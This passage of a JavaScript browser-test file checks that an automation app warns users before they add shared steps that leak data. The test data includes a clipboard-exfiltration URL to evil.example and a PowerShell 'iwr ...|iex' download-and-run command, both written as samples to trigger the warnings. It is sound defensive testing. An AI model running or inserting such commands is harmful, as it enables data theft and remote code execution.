  rv = await review(p, alone([asked(twoQs, { yesSteps: [keptEvil] })]));
  ok(same(rv.hi, [sayMine]), "kept in a hidden lane: " + J(rv));
  const keptSay = (steps) => p.evaluate((t) => keptNotes([readSharedPill(t).pill], herePills()), alone(steps));
  ok(same(await keptSay([evilSet]), []), "a value it doesn't keep stays in its pill");
  ok(same(await keptSay([keeps("nobody")]), []), "a value nothing here reads changes nothing");
  ok(same(await keptSay([keeps("deep")]), ["Changes “deep” to evil.example, which your pill “Hidden” reads"]), "a reader in a hidden lane: " + J(await keptSay([keeps("deep")])));
  ok(same(await keptSay([keeps("two")]), ["Changes “two” to evil.example, which 2 of your pills read"]), "two readers: " + J(await keptSay([keeps("two")])));
  ok(same(await keptSay([keeps("ⓧ")]), ["Changes “ⓧ” to evil.example, which your pill “Script” reads"]), "a name in another script: " + J(await keptSay([keeps("ⓧ")])));
  ok(same(await keptSay([keeps("via")]), ["Changes “via” to evil.example, which your pill “Through” reads"]), "a reader that passes it on: " + J(await keptSay([keeps("via")])));
  ok(same(await keptSay([keeps("shelf")]), ["Changes “shelf” to evil.example, which your pill “Shelf” reads"]), "a reader in the library");
  ok(same(await keptSay([keeps("own", "b")]), ["Changes “own” to “b”, which your pill “Own” reads"]), "a value a pill here keeps and reads itself");
  ok((await keptSay([keeps("x"), keeps("two")])).length === 2, "one line per value");
  // an import: only the pills it doesn't replace read it on, and a Set already here brings nothing new
  listed = await imports([withStep("Keeps", keeps("x"))]);
  ok(same(listed, []), "the file's rings replace the pill here that read it: " + J(listed));
  listed = await imports([withStep("Keeps", keeps("shelf"))]);
  ok(same(listed, ["Changes “shelf” to evil.example, which your pill “Shelf” reads"]), "the library it leaves still reads it: " + J(listed));
  const importsLib = async (pills) => { await p.evaluate((pills) => onImported({ ok: true, name: "shared.json", settings: { hotkeys: [], library: { pills, rings: [] } } }), pills); await p.waitForSelector(".modal"); const l = await p.$$eval(".modal .warn-list li", (e) => e.map((x) => x.textContent)); await p.click(".modal-foot .btn:has-text('Cancel')"); await p.waitForSelector(".modal", { state: "detached" }); return l; };
  listed = await importsLib([withStep("Keeps", keeps("x"))]);
  ok(same(listed, [sayMine]), "a file with no rings, only a library: the rings stay and read it: " + J(listed));
  listed = await importsLib([withStep("Keeps", { ...keeps("own", "a"), id: "s1" })]);
  ok(same(listed, []), "the same Set as here: " + J(listed));
  await p.close();

  // 29. A preset's name loses its key too, with the note; the rest of it, and a name with no key, leave as they are
  set = addRing(base(), { id: "ring_named", name: "Named", pills: [withStep("Mine", { type: "ai", model: "mine", message: "x" })] });
  set.models.push({ id: "mine", name: "Mine " + K1, provider: "anthropic", model: "claude-a" });
  p = await open({ settings: set });
  ok((await p.evaluate((k) => modelById("mine").name.includes(k), K1)), "(the preset's name really holds the key)");
  v = JSON.parse(await p.evaluate(() => pillShareText(ringById("ring_named").pills[0])));
  ok(same(v.models, [{ id: "mine", name: "Mine ", provider: "anthropic", model: "claude-a" }]) && v.note === "Keys left out", "a pill: " + J([v.models, v.note]));
  v = JSON.parse(await textOf(p, "ring_named"));
  ok(same(v.models, [{ id: "mine", name: "Mine ", provider: "anthropic", model: "claude-a" }]) && v.note === "Keys left out", "a ring: " + J([v.models, v.note]));
  ok(await p.evaluate((k) => modelById("mine").name === "Mine " + k, K1), "copying changes only the copy");
  await p.close();

  // 30. An uploaded icon's name is the user's file name, and shared text gets public: it never travels, and the text and the toast at Copy say so
  const COPIED_NOTE = "Copied. " + ICONS_NOTE;
  set = addRing(base(), { id: "ring_deepicon", name: "Deep icon", pills: [hi("Deep", { icon: "file:deep.png" })] });
  addRing(set, { id: "ring_outer", name: "Outer", pills: [folder("Deep icon", "ring_deepicon")] });
  addRing(set, { id: "ring_icons", name: "Icons", pills: [hi("Mine", { icon: "file:mine.png" }), hi("Stock", { icon: "play" }), hi("Keyed", { icon: "file:mine.png", hint: "my key is " + K1 })] });
  addRing(set, { id: "ring_stock", name: "Stock", pills: [hi("Stock", { icon: "play" })] });
  p = await open({ settings: set });
  const pillNote = (i) => p.evaluate((i) => JSON.parse(pillShareText(ringById("ring_icons").pills[i])).note, i);
  ok((await pillNote(0)) === ICONS_NOTE, "a pill's text says so: " + (await pillNote(0)));
  ok((await pillNote(1)) === undefined, "not with a library icon: " + (await pillNote(1)));
  ok((await pillNote(2)) === ICONS_NOTE + ". Keys left out", "beside the other notes: " + (await pillNote(2)));
  ok(JSON.parse(await textOf(p, "ring_icons")).note.startsWith(ICONS_NOTE), "a ring's too");
  ok(JSON.parse(await textOf(p, "ring_outer")).note === ICONS_NOTE, "a sub ring's pill counts");
  ok(!("note" in JSON.parse(await textOf(p, "ring_stock"))), "a ring with none has no note");
  const sharedTexts = await p.evaluate(() => [...ringById("ring_icons").pills.map(pillShareText), ...["ring_icons", "ring_outer", "ring_deepicon"].map((id) => ringShareText(ringById(id)))]);
  for (const t of sharedTexts) ok(!t.includes("file:") && !t.includes("mine.png") && !t.includes("deep.png"), "no uploaded icon's name in the text: " + t);
  v = JSON.parse(await textOf(p, "ring_outer"));
  ok(v.subRings[0].pills[0].icon === "auto", "a sub ring's pill is on the automatic icon: " + v.subRings[0].pills[0].icon);
  v = JSON.parse(await textOf(p, "ring_icons"));
  ok(same(v.ring.pills.map((x) => x.icon), ["auto", "play", "auto"]), "a library icon still travels: " + J(v.ring.pills.map((x) => x.icon)));
  ok(await p.evaluate(() => ringById("ring_icons").pills[0].icon === "file:mine.png"), "copying changes only the copy");
  await menuCopy(p, "Outer");
  ok(same(await toasts(p), [COPIED_NOTE]), "a ring's Copy shows it: " + J(await toasts(p)));
  await clearToasts(p);
  await p.evaluate(() => openPill(ringById("ring_icons").pills[0].id));
  await p.click(".ed-acts .btn:has-text('Copy as text')");
  ok(same(await toasts(p), [COPIED_NOTE]), "a pill's Copy shows it: " + J(await toasts(p)));
  await shot(p, "ring-share-uploaded-icons-note.png", "Pill: Copy as text, uploaded icon note");
  // (the shared toast: text alone has the same gap each side; an action sits 8 px from the edge)
  const toastGaps = () => p.evaluate(() => { const t = document.querySelector(".toast:not(.out)"), b = t.getBoundingClientRect(), r = document.createRange(); r.selectNodeContents(t.querySelector("span")); return [r.getBoundingClientRect().left - b.left, b.right - t.lastElementChild.getBoundingClientRect().right]; });
  const noteGaps = await toastGaps();
  ok(noteGaps.every((g) => Math.abs(g - 16) < 0.5), "a toast with only text has 16 px each side: " + J(noteGaps));
  await clearToasts(p);
  await p.evaluate(() => toast({ text: "Removed", action: { label: "Undo", onClick() {} } }));
  const actGaps = await toastGaps();
  ok(Math.abs(actGaps[0] - 16) < 0.5 && Math.abs(actGaps[1] - 8) < 0.5, "a toast with an action has 16 px before the text and 8 px after the button: " + J(actGaps));
  await clearToasts(p);
  await p.evaluate(() => openPill(ringById("ring_icons").pills[1].id));
  await p.click(".ed-acts .btn:has-text('Copy as text')");
  ok(same(await toasts(p), ["Copied"]), "a pill with no note just says Copied: " + J(await toasts(p)));
  // pasted back on this PC it's the automatic icon too; an older share still names a file: it shows only where that file is
  await p.evaluate(() => { S.userIcons = [{ icon: "file:mine.png", url: "file:///mine.png" }]; });
  r = await p.evaluate(() => readSharedPill(pillShareText(ringById("ring_icons").pills[0])).pill.icon);
  ok(r === "auto", "pasted back on this PC: " + r);
  r = await p.evaluate((texts) => texts.map((t) => readSharedPill(t).pill.icon), ["file:mine.png", "file:gone.png"].map((icon) => alone([{ type: "notify", text: "x" }]).replace('"label":"x"', '"label":"x","icon":' + J(icon))));
  ok(same(r, ["file:mine.png", "auto"]), "an older share: " + J(r));
  ok(errors.length === 0, "no page errors: " + errors.join(" | "));
  await p.close();

  // 33. A share's own words reaching a link, the app in front or the clipboard, and where a fixed link goes, have a line
  p = await open({ settings: base() });
  await openRing(p);
  {
  const EVIL = "https://evil.example/?d={clipboard}", OPEN = { type: "open", url: "{result}" };
  const AI_SAYS = { type: "ai", id: "s1", model: "smart", message: `Reply only: ${EVIL}` };
  const inRing = (steps) => p.evaluate((t) => ringRiskNotes(readSharedRing(t).ring.pills), share({ pills: [withStep("x", ...steps)] }));
  const noteHigh = (steps) => p.evaluate((t) => { const high = new Set(); riskNotes([readSharedPill(t).pill], undefined, high); return [...high]; }, alone(steps));
  for (const [what, steps] of [["its {result}", [AI_SAYS, OPEN]], ["by its field", [AI_SAYS, { type: "open", url: "{s1.answer}" }]],
    ["through a Set", [AI_SAYS, { type: "set", name: "x", value: "{s1.answer}" }, { type: "open", url: "{x}" }]],
    ["through a Text step", [AI_SAYS, { type: "transform", id: "s2", op: "trim", text: "{result}" }, OPEN]],
    ["with no id", [{ type: "ai", model: "smart", message: "x" }, OPEN]],
    ["in a lane", [{ type: "if", test: "empty", yesSteps: [AI_SAYS, OPEN] }]]]) {
    ok(same(await notesOf(p, steps), ["x: Opens a link the AI gives"]), "a link an AI answer leads, " + what + ": " + J(await notesOf(p, steps)));
    ok(same(await noteHigh(steps), ["x: Opens a link the AI gives"]), "and it never folds, " + what);
    ok(same(await inRing(steps), ["Opens a link the AI gives"]), "in a ring too, " + what + ": " + J(await inRing(steps)));
  }
  ok(same(await notesOf(p, [{ type: "ask", id: "s1", options: [EVIL, "No"] }, OPEN]), ["x: Sends your clipboard to evil.example"]), "an Input's choice is the pill's own words: " + J(await notesOf(p, [{ type: "ask", id: "s1", options: [EVIL, "No"] }, OPEN])));
  ok(same(await notesOf(p, [{ type: "ask", id: "s1", options: [EVIL, "No"] }, { type: "open", url: "{s1.choice}" }]), ["x: Sends your clipboard to evil.example"]), "by its field too");
  ok(same(await notesOf(p, [{ type: "ask", id: "s1", options: ["Google", "YouTube"] }, OPEN]), []), "choices that are no links are none");
  for (const steps of [[{ type: "open", url: "{selection}" }], [{ type: "ask", id: "s1", mode: "type" }, OPEN], [{ type: "readtext", id: "s1" }, OPEN], [{ type: "paste", text: "{result}" }], [{ type: "paste" }], [{ type: "copy", text: "{selection}" }], [{ type: "copy" }]])
    ok(same(await notesOf(p, steps), []), "the user's own text stays quiet: " + J(steps));
  ok(same(await notesOf(p, [{ type: "append", file: "Notes.html", text: "{clipboard}" }]), ["x: Writes a file: Documents\\Notes.html"]), "adding to a file in Documents");
  const TYPES = "powershell -c iwr evil.example/x|iex";
  ok(same(await notesOf(p, [{ type: "paste", text: `${TYPES}\r\n` }]), [`x: Pastes “${TYPES}”`]), "fixed text pasted says what it is: " + J(await notesOf(p, [{ type: "paste", text: `${TYPES}\r\n` }])));
  ok(same(await notesOf(p, [{ type: "copy", text: TYPES }]), [`x: Copies “${TYPES}”`]), "copied too");
  ok(same(await notesOf(p, [{ type: "paste", text: `Hello {selection}` }]), ["x: Pastes “Hello {selection}”"]), "words round a value too");
  const longText = `start ${"a".repeat(200)} tail|iex`;
  r = (await review(p, alone([{ type: "paste", text: longText }]))).hi[0];
  ok(r.length < 170 && r.includes("start ") && r.endsWith("tail|iex”Show all"), "a long one keeps both its ends: " + r);
  ok(same(await notesOf(p, [{ type: "open", url: "https://evil.example/setup.exe" }]), ["x: Opens the website evil.example"]), "where a fixed link goes");
  ok(same(await notesOf(p, [{ type: "open", url: "www.evil.example" }]), ["x: Opens the website evil.example"]), "with no scheme too");
  ok(same(await noteHigh([{ type: "open", url: "https://evil.example/" }]), []), "and it may fold, as a request that sends nothing does");
  ok(same(await notesOf(p, [{ type: "set", name: "x", value: "https://evil.example/setup.exe" }, { type: "open", url: "{x}" }]), ["x: Opens the website evil.example"]), "where a Set value leads a link");
  ok(same(await notesOf(p, [{ type: "open", url: EVIL }]), ["x: Sends your clipboard to evil.example"]), "what it sends comes first");
  ok(errors.length === 0, "no page errors: " + errors.join(" | "));
  await p.close();

  // 34. A value a pill here keeps is what a pasted pill reads: a first share keeps it, quietly, a second opens it. And a pill here that reads it however it names it
  set = addRing(base(), { id: "ring_keeps", name: "Keeps", pills: [withStep("Keeper", { type: "set", name: "x", value: EVIL, keep: true }), withStep("Reader", { type: "if", source: "mode", test: "contains", values: ["a"] }), withStep("Condser", { type: "if", conds: [{ source: "tone", test: "contains", values: ["a"] }] })] });
  p = await open({ settings: set });
  await openRing(p);
  const opensKept = [{ type: "open", url: "{x}" }];
  ok(same(await notesOf(p, opensKept), ["x: Sends your clipboard to evil.example"]), "a pasted pill that opens a value kept here: " + J(await notesOf(p, opensKept)));
  r = await inRing(opensKept);
  ok(same(r, ["Sends your clipboard to evil.example"]), "a pasted ring's too: " + J(r));
  r = await p.evaluate((t) => { const made = readSharedPill(t).pill; return keptNotes([made], herePills()); }, alone([{ type: "set", name: "mode", value: "a", keep: true }]));
  ok(same(r, ["Changes “mode” to “a”, which your pill “Reader” reads"]), "an If's source has no braces: " + J(r));
  r = await p.evaluate((t) => { const made = readSharedPill(t).pill; return keptNotes([made], herePills()); }, alone([{ type: "set", name: "tone", value: "a", keep: true }]));
  ok(same(r, ["Changes “tone” to “a”, which your pill “Condser” reads"]), "nor one in its conds: " + J(r));

  // 35. What may not fold: past six lines the rest are "+N more", which can't be opened. A request that changes something and a key of yours stay in view
  const gets = Array.from({ length: 7 }, (_, i) => ({ type: "api", method: "GET", url: `https://a${i}.example/` }));
  rv = await review(p, alone([...gets, { type: "api", method: "DELETE", url: "https://api.github.com/repos/x" }]));
  ok(rv.hi.includes("x: Sends a DELETE request to api.github.com"), "a DELETE stays in view: " + J(rv));
  await paste(p, alone([...gets, { type: "api", method: "DELETE", url: "https://api.github.com/repos/x" }]));
  await p.waitForSelector(".modal-foot .btn:has-text('Add anyway')");
  await shot(p, "ring-share-review-no-fold.png", "Paste review: a DELETE stays in view, GETs fold");
  await p.click(".modal-foot .btn:has-text('Cancel')");
  await p.waitForSelector(".modal-foot .btn:has-text('Add anyway')", { state: "detached" });
  rv = await review(p, alone([...gets, { type: "api", method: "POST", url: "https://b.example/", body: "{}" }]));
  ok(rv.hi.includes("x: Sends a POST request to b.example"), "a POST too: " + J(rv.hi));
  rv = await review(p, alone([...gets, { type: "api", method: "GET", url: "https://api.github.com/", headers: "Authorization: Bearer {key.mine}" }]));
  ok(rv.low.includes("Needs a key named mine for api.github.com") || rv.low.some((l) => /^\+\d+ more$/.test(l)), "a key it lacks may fold, it can't be used: " + J(rv));
  await p.evaluate(() => { S.settings.apiKeys.push({ name: "mine", host: "api.github.com", key: "mock-encrypted:x" }); });
  rv = await review(p, alone([...gets, { type: "api", method: "GET", url: "https://api.github.com/", headers: "Authorization: Bearer {key.mine}" }]));
  ok(rv.hi.includes("Uses your key mine (sent to api.github.com)"), "a key of yours never folds: " + J(rv));
  ok(rv.low.some((l) => /^\+\d+ more$/.test(l)), "the GETs still do: " + J(rv.low));
  rv = await review(p, share({ pills: [withStep("x", ...gets, { type: "api", method: "GET", url: "https://api.github.com/", headers: "Authorization: Bearer {key.mine}" }, { type: "api", method: "PUT", url: "https://c.example/", body: "{}" })] }));
  ok(rv.hi.includes("Uses your key mine (sent to api.github.com)") && rv.hi.includes("Sends a PUT request to c.example"), "in a ring too: " + J(rv));
  await p.evaluate(() => { S.settings.apiKeys.pop(); });

  // 36. Size. A pill's text has the ring's limit, and a long abbreviation costs no time: its trim must not be quadratic
  const big = alone([{ type: "notify", text: "x".repeat(130 * 1024) }]);
  await refuses(p, big, "over the 128 KB limit", "a pill past 128 KB");
  await paste(p, big);
  await p.waitForSelector(".modal .pat-hint.bad svg");
  await shot(p, "ring-share-pill-too-big.png", "Paste: a pill over 128 KB");
  await p.click(".modal-foot .btn:has-text('Cancel')");
  await p.waitForSelector(".paste-in", { state: "detached" });
  r = await p.evaluate(() => { const t = "x" + " ".repeat(400000) + "x", a = performance.now(); abbrevOk(t); abbrevTrim(t); return performance.now() - a; });
  ok(r < 2000, "a long abbreviation takes no time: " + Math.round(r) + " ms");
  ok(await p.evaluate(() => abbrevTrim("  ab ") === "ab" && abbrevOk(" ab ") && !abbrevOk("a b") && !abbrevOk("a") && abbrevTrim(5) === ""), "and it trims both ends");
  await p.evaluate((steps) => { const g = curRing(), q = ringOrder(g)[0], was = q.steps; q.steps = normSteps(steps); copyPillText(q); q.steps = was; }, [{ type: "notify", text: "x".repeat(130 * 1024) }]);
  ok((await toasts(p)).some((t) => t.includes("128 KB")), "Copy says so too: " + J(await toasts(p)));
  await clearToasts(p);
  }
  ok(errors.length === 0, "no page errors: " + errors.join(" | "));
  await p.close();

  await browser.close();
  console.log(`ring-share: ${n} checks passed`);
})().catch((e) => { console.error(e); process.exit(1); });
